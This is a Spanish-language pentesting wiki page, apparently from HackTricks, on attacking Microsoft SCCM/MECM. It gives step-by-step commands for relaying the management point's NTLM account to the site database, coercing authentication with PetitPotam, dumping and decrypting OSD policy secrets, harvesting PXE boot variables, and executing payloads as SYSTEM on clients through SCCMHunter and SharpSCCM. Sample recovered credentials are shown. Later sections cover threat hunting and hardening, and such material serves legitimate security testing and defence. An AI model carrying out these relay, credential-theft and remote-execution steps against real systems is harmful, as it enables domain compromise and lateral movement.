# <span class="translation-source-anchor" id="sccm--mecm-abuse-policy-secrets-and-client-execution"></span>Abuso de SCCM / MECM: secretos de políticas y ejecución en clientes

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tldr"></span>En resumen
Al obligar a un **punto de administración (MP) de System Center Configuration Manager (SCCM)** a autenticarse mediante SMB/RPC y **retransmitir** esa cuenta de equipo NTLM al **sitio de la base de datos (MSSQL)** , se obtienen permisos `smsdbrole_MP` / `smsdbrole_MPUserSvc`.  Estos roles permiten llamar a un conjunto de procedimientos almacenados que exponen blobs de políticas de **implementación del sistema operativo (OSD)** (credenciales de la cuenta de acceso a la red, variables de secuencia de tareas, etc.).  Los blobs están codificados en hexadecimal y cifrados, pero se pueden decodificar y descifrar con **PXEthief** para obtener secretos en texto sin formato.<sup>[[2]](#references)</sup>

Cadena de ataque de alto nivel:
1. Detectar el MP y la base de datos del sitio ↦ endpoint HTTP sin autenticación `/SMS_MP/.sms_aut?MPKEYINFORMATIONMEDIA`.
2. Iniciar `ntlmrelayx.py -t mssql://<SiteDB> -ts -socks`.
3. Forzar la autenticación del MP mediante **PetitPotam**, PrinterBug, DFSCoerce, etc.
4. Conectarse a través del proxy SOCKS con `mssqlclient.py -windows-auth` usando la cuenta retransmitida **<DOMAIN>\\<MP-host>$** .
5. Execute:
   * `use CM_<SiteCode>`
   * `exec MP_GetMachinePolicyAssignments N'<UnknownComputerGUID>',N''`
   * `exec MP_GetPolicyBody N'<PolicyID>',N'<Version>'`   (o `MP_GetPolicyBodyAfterAuthorization`)
6. Quitar la BOM `0xFFFE`, `xxd -r -p` → XML  → `python3 pxethief.py 7 <hex>`.

Se recuperan secretos como `OSDJoinAccount/OSDJoinPassword`, `NetworkAccessUsername/Password`, etc., sin tocar PXE ni los clientes.<sup>[[1]](#references)[[3]](#references)</sup>

---

## <span class="translation-source-anchor" id="1-enumerating-unauthenticated-mp-endpoints"></span>1. Enumeración de endpoints del MP sin autenticación
La extensión ISAPI del MP, **GetAuth.dll** , expone varios parámetros que no requieren autenticación (salvo que el sitio solo use PKI):<sup>[[1]](#references)</sup>

| Parámetro | Propósito |
|-----------|---------|
| `MPKEYINFORMATIONMEDIA` | Devuelve la clave pública del certificado de firma del sitio + los GUID de los dispositivos **Todos los equipos desconocidos** *x86* / *x64* . |
| `MPLIST` | Muestra todos los puntos de administración del sitio. |
| `SITESIGNCERT` | Devuelve el certificado de firma del sitio primario (permite identificar el servidor del sitio sin LDAP). |

Obtener los GUID que actuarán como **clientID** para las consultas posteriores a la base de datos:
```bash
curl http://MP01.contoso.local/SMS_MP/.sms_aut?MPKEYINFORMATIONMEDIA | xmllint --format -
```

---

## <span class="translation-source-anchor" id="2-relay-the-mp-machine-account-to-mssql"></span>2. Retransmitir la cuenta de equipo del MP a MSSQL
```bash
# 1. Start the relay listener (SMB→TDS)                              
ntlmrelayx.py -ts -t mssql://10.10.10.15 -socks -smb2support

# 2. Trigger authentication from the MP (PetitPotam example)
python3 PetitPotam.py 10.10.10.20 10.10.10.99 \
       -u alice -p P@ssw0rd! -d CONTOSO -dc-ip 10.10.10.10
```
Cuando se active la coerción, debería aparecer algo como esto:
```
[*] Authenticating against mssql://10.10.10.15 as CONTOSO/MP01$ SUCCEED
[*] SOCKS: Adding CONTOSO/MP01$@10.10.10.15(1433)
```

---

## <span class="translation-source-anchor" id="3-identify-osd-policies-via-stored-procedures"></span>3. Identificar las políticas OSD mediante procedimientos almacenados
Conéctate a través del proxy SOCKS (puerto 1080 de forma predeterminada):<sup>[[1]](#references)</sup>
```bash
proxychains mssqlclient.py CONTOSO/MP01$@10.10.10.15 -windows-auth
```
Cambia a la base de datos **CM_<SiteCode>** (usa el código de sitio de 3 dígitos, p. ej., `CM_001`).

### <span class="translation-source-anchor" id="31--find-unknown-computer-guids-optional"></span>3.1  Buscar GUID de equipos desconocidos (opcional)
```sql
USE CM_001;
SELECT SMS_Unique_Identifier0
FROM dbo.UnknownSystem_DISC
WHERE DiscArchKey = 2; -- 2 = x64, 0 = x86
```

### <span class="translation-source-anchor" id="32--list-assigned-policies"></span>3.2  Enumerar las políticas asignadas
```sql
EXEC MP_GetMachinePolicyAssignments N'e9cd8c06-cc50-4b05-a4b2-9c9b5a51bbe7', N'';
```
Cada fila contiene `PolicyAssignmentID`,`Body` (hexadecimal), `PolicyID`, `PolicyVersion`.

Céntrate en las políticas:
* **NAAConfig** – Credenciales de la cuenta de acceso a la red
* **TS_Sequence** – Variables de la secuencia de tareas (OSDJoinAccount/Password)
* **CollectionSettings** – Puede contener cuentas para ejecutar como

### <span class="translation-source-anchor" id="33--retrieve-full-body"></span>3.3  Recuperar el cuerpo completo
Si ya tienes `PolicyID` y `PolicyVersion`, puedes omitir el requisito de clientID usando:
```sql
EXEC MP_GetPolicyBody N'{083afd7a-b0be-4756-a4ce-c31825050325}', N'2.00';
```
> IMPORTANTE: En SSMS, aumenta “Maximum Characters Retrieved” (>65535) o el blob se truncará.

---

## <span class="translation-source-anchor" id="4-decode--decrypt-the-blob"></span>4. Decodificar y descifrar el blob
```bash
# Remove the UTF-16 BOM, convert from hex → XML
echo 'fffe3c003f0078…' | xxd -r -p > policy.xml

# Decrypt with PXEthief (7 = decrypt attribute value)
python3 pxethief.py 7 $(xmlstarlet sel -t -v "//value/text()" policy.xml)
```
Ejemplo de secretos recuperados:
```
OSDJoinAccount : CONTOSO\\joiner
OSDJoinPassword: SuperSecret2025!
NetworkAccessUsername: CONTOSO\\SCCM_NAA
NetworkAccessPassword: P4ssw0rd123
```

---

## <span class="translation-source-anchor" id="5-relevant-sql-roles--procedures"></span>5. Roles y procedimientos SQL pertinentes
Al retransmitir, el inicio de sesión se asigna a:<sup>[[1]](#references)</sup>
* `smsdbrole_MP`
* `smsdbrole_MPUserSvc`

Estos roles exponen decenas de permisos EXEC; los más importantes que se usan en este ataque son:

| Procedimiento almacenado | Propósito |
|------------------|---------|
| `MP_GetMachinePolicyAssignments` | Enumerar las políticas aplicadas a un `clientID`. |
| `MP_GetPolicyBody` / `MP_GetPolicyBodyAfterAuthorization` | Devolver el cuerpo completo de la política. |
| `MP_GetListOfMPsInSiteOSD` | Devuelto por la ruta `MPKEYINFORMATIONMEDIA`. |

Puedes inspeccionar la lista completa con:
```sql
SELECT pr.name
FROM   sys.database_principals AS dp
JOIN   sys.database_permissions AS pe ON pe.grantee_principal_id = dp.principal_id
JOIN   sys.objects AS pr ON pr.object_id = pe.major_id
WHERE  dp.name IN ('smsdbrole_MP','smsdbrole_MPUserSvc')
  AND  pe.permission_name='EXECUTE';
```

---

## <span class="translation-source-anchor" id="6-pxe-boot-media-harvesting-sharppxe"></span>6. Recopilación de medios de arranque PXE (SharpPXE)
* **Respuesta PXE por UDP/4011**: envía una solicitud de arranque PXE a un punto de distribución configurado para PXE. La respuesta de proxyDHCP revela rutas de arranque como `SMSBoot\\x64\\pxe\\variables.dat` (configuración cifrada) y `SMSBoot\\x64\\pxe\\boot.bcd`, además de un blob de clave cifrado opcional.<sup>[[4]](#references)</sup>
* **Recuperar los artefactos de arranque mediante TFTP**: usa las rutas devueltas para descargar `variables.dat` mediante TFTP (sin autenticación). El archivo es pequeño (unos pocos KB) y contiene las variables cifradas del medio.
* **Descifrar o descifrar por fuerza bruta**:
  - Si la respuesta incluye la clave de descifrado, pásasela a **SharpPXE** para descifrar directamente `variables.dat`.
  - Si no se proporciona ninguna clave (medio PXE protegido por una contraseña personalizada), SharpPXE genera un hash compatible con **Hashcat** de tipo `$sccm$aes128$...` para intentar descifrarlo sin conexión. Una vez recuperada la contraseña, descifra el archivo.
* **Analizar el XML descifrado**: las variables en texto sin formato contienen metadatos de implementación de SCCM (**URL del punto de administración**, **código de sitio**, GUID del medio y otros identificadores). SharpPXE los analiza e imprime un comando de **SharpSCCM** listo para ejecutar, con los parámetros GUID/PFX/sitio completados para facilitar el abuso posterior.
* **Requisitos**: solo se necesita conectividad de red con el receptor PXE (UDP/4011) y TFTP; no se requieren privilegios de administrador local.

---

## <span class="translation-source-anchor" id="7-sccm-client-execution-for-lateral-movement"></span>7. Ejecución de clientes SCCM para el movimiento lateral

Esto es un **abuso de la autoridad legítima de implementación**, no una vulnerabilidad de SCCM sin autenticación: el operador ya debe tener un rol que permita implementar aplicaciones o crear y aprobar scripts de cliente (o controlar un componente o una cuenta con esos permisos). La ejecución resultante puede realizarse como el usuario que inició sesión o como `SYSTEM`, lo que convierte un plano de control de SCCM comprometido en un recurso de gran impacto para el movimiento lateral.<sup>[[5]](#references)[[6]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="client-scripts-with-sccmhunter"></span>Scripts de cliente con SCCMHunter

Después de conectarte al servidor del sitio con [SCCMHunter](https://github.com/garrettfoster13/sccmhunter), resuelve el destino a su ID de recurso SCCM, accede a su contexto y envía un script de PowerShell. La herramienta puede crear, aprobar y ejecutar el script temporal de SCCM, recuperar su resultado y eliminarlo; los sitios que prohíben que un autor apruebe su propio script requieren credenciales de aprobación independientes.<sup>[[6]](#references)[[7]](#references)</sup>

```bash
python3 sccmhunter.py admin -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -ip <SITE_SERVER>
() C:\ >> get_device <TARGET>
() (C:\) >> interact <RESOURCE_ID>
(<RESOURCE_ID>) (C:\) >> script /path/to/payload.ps1
```

La relación habitual de procesos antecesores en el cliente es `CcmExec.exe -> PowerShell.exe`. Si el script escribe mediante `$env:USERPROFILE` y el resultado aparece en una ruta bajo `C:\Windows\System32\config\systemprofile`, el contexto de ejecución seleccionado fue `SYSTEM`.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="application-deployment-with-sharpsccm"></span>Implementación de aplicaciones con SharpSCCM

[SharpSCCM](https://github.com/Mayyhem/SharpSCCM) puede crear una aplicación o implementación temporal para un dispositivo y ejecutar un comando, una ruta local o una ruta UNC. `-s` selecciona el contexto `SYSTEM`; si no se especifica, `exec` usa de forma predeterminada el usuario que inició sesión. La ruta ya debe ser accesible desde el destino o contexto seleccionado.<sup>[[5]](#references)[[7]](#references)</sup>

```powershell
SharpSCCM.exe exec -d <TARGET_DEVICE> -p C:\Temp\payload.exe -s
```

La ejecución de aplicaciones tiene una relación de procesos antecesores distinta de la función de scripts de cliente. `CcmExec.exe` recibe la directiva y usa `CITaskMgr.dll` para enviar una solicitud WMI local asincrónica; el proceso `WmiPrvSE.exe`, que ya está en ejecución y hospeda el proveedor de SCCM, crea el proceso. Por consiguiente, un detector limitado a `CcmExec.exe -> PowerShell.exe` no detecta la ejecución mediante la implementación de aplicaciones.<sup>[[7]](#references)[[8]](#references)</sup>

```text
CcmExec.exe
  -> CITaskMgr.dll
  -> root\CCM\CIModels:CCM_AppDeliveryType.EnforceApp
  -> IWbemServices::ExecMethodAsync

WmiPrvSE.exe
  -> AppProvider.dll -> ScriptHandler.dll -> AppExcnLib.dll
  -> ccmcore.dll!CcmCreateProcessEx / CcmCreateProcessAsUserEx
  -> CreateProcessW / CreateProcessAsUserW
  -> deployed process
```

La solicitud incluye `AppDeliveryTypeId`, `Revision`, `ContentPath`, `ActionType`, `UserSid` y `SessionId`. `AppProvider.dll` lee esas entradas, resuelve el synclet de implementación y llega a `AppExcnLib.dll!CAppExecutionLibrary_RunCmdAsUser`; el contenedor de SCCM en `ccmcore.dll` crea entonces el proceso. Esto explica por qué se registra `WmiPrvSE.exe`, en lugar de `CcmExec.exe`, como proceso principal de la carga útil.<sup>[[7]](#references)</sup>

> **Pista para la ingeniería inversa:** en una llamada COM de 64 bits descompilada como `(**(code **)(*services + 0xc8))(services, ...)`, divide el desplazamiento en bytes por el tamaño del puntero: `0xc8 / 8 = 25`. Al asignar el índice 25 en `IWbemServices` se identifica `ExecMethodAsync`, que retorna de inmediato mientras WMI reenvía la solicitud al proveedor.<sup>[[7]](#references)[[8]](#references)</sup>

### <span class="translation-source-anchor" id="hunting-application-and-package-execution"></span>Búsqueda de amenazas en aplicaciones y ejecución de paquetes

Correlaciona las **cargas de módulos con la creación de procesos**, en lugar de depender únicamente de los nombres de los procesos principales. Con la telemetría de carga de imágenes de Sysmon habilitada, busca instancias de `WmiPrvSE.exe` que carguen `C:\Windows\CCM\AppProvider.dll` y, después, une el `ProcessGuid` de ese proceso con los eventos posteriores de creación de procesos cuyo `ParentProcessGuid` coincida. Agrupa la imagen secundaria y la línea de comandos en todos los puntos de conexión: conviene priorizar una carga útil detectada en solo unos pocos clientes frente a un iniciador de implementación común. La rareza es una heurística, no una prueba: existen implementaciones puntuales legítimas y un adversario puede realizar una implementación amplia.<sup>[[7]](#references)</sup>

Ten en cuenta estos puntos ciegos al establecer una línea base:<sup>[[7]](#references)</sup>

- Una aplicación x86 puede generar `WmiPrvSE.exe -> C:\Windows\CCM\Ccm32BitLauncher.exe -> application` en lugar de un proceso secundario directo de la aplicación.
- Una implementación de **paquete** puede omitir por completo `WmiPrvSE.exe`: `CcmExec.exe -> Ccm32BitLauncher.exe -> package payload`.
- Una implementación de aplicaciones puede iniciar PowerShell intencionalmente, lo que genera `WmiPrvSE.exe -> PowerShell.exe`; el registro de bloques de script de PowerShell (ID de evento `4104`) sigue siendo útil para recuperar el contenido del script.

En los clientes, recopila `C:\Windows\CCM\Logs\AppEnforce.log` para obtener detalles de la aplicación de instalaciones y desinstalaciones de aplicaciones. En cambio, `execmgr.log` registra paquetes y secuencias de tareas, así que ingiere ambos archivos al buscar amenazas en las rutas de implementación de aplicaciones y paquetes.<sup>[[9]](#references)</sup>

---

## <span class="translation-source-anchor" id="8-detection--hardening"></span>8. Detección y fortalecimiento de la seguridad
1. **Supervisa los inicios de sesión de MP** : cualquier cuenta de equipo de MP que inicie sesión desde una IP distinta a la de su host ≈ retransmisión.<sup>[[1]](#references)</sup>
2. Habilita **Protección ampliada para la autenticación (EPA)** en la base de datos del sitio (`PREVENT-14`).
3. Deshabilita NTLM si no se usa, exige la firma SMB y restringe RPC (
   las mismas mitigaciones que se usan contra `PetitPotam`/`PrinterBug`).
4. Refuerza la comunicación entre MP y DB con IPSec / TLS mutuo.
5. **Limita la exposición de PXE** : restringe UDP/4011 y TFTP a VLAN de confianza mediante el firewall, exige contraseñas de PXE y genera alertas ante descargas TFTP de `SMSBoot\\*\\pxe\\variables.dat`.<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="see-also"></span>Véase también
* Conceptos básicos de retransmisión NTLM:
  
{{#ref}}
  ../ntlm/README.md
  {{#endref}}

* Abuso de MSSQL y explotación posterior:
  
{{#ref}}
  abusing-ad-mssql.md
  {{#endref}}

## <span class="translation-source-anchor" id="references"></span>Referencias
- [1] [Quiero hablar con su gerente: robo de secretos mediante retransmisiones de puntos de administración](https://specterops.io/blog/2025/07/15/id-like-to-speak-to-your-manager-stealing-secrets-with-management-point-relays/)
- [2] [PXEthief](https://github.com/MWR-CyberSec/PXEThief)
- [3] [Misconfiguration Manager – ELEVATE-4 y ELEVATE-5](https://github.com/subat0mik/Misconfiguration-Manager)
- [4] [SharpPXE](https://github.com/leftp/SharpPXE)
- [5] [SharpSCCM](https://github.com/Mayyhem/SharpSCCM)
- [6] [SCCMHunter](https://github.com/garrettfoster13/sccmhunter)
- [7] [Desenmascarar la ejecución de aplicaciones de SCCM](https://specterops.io/blog/2026/09/10/unmasking-sccm-application-execution/)
- [8] [Método IWbemServices::ExecMethodAsync](https://learn.microsoft.com/en-us/windows/win32/api/wbemcli/nf-wbemcli-iwbemservices-execmethodasync)
- [9] [Referencia al archivo de registro - Configuration Manager](https://learn.microsoft.com/en-us/intune/configmgr/core/plan-design/hierarchy/log-files)

{{#include ../../banners/hacktricks-training.md}}
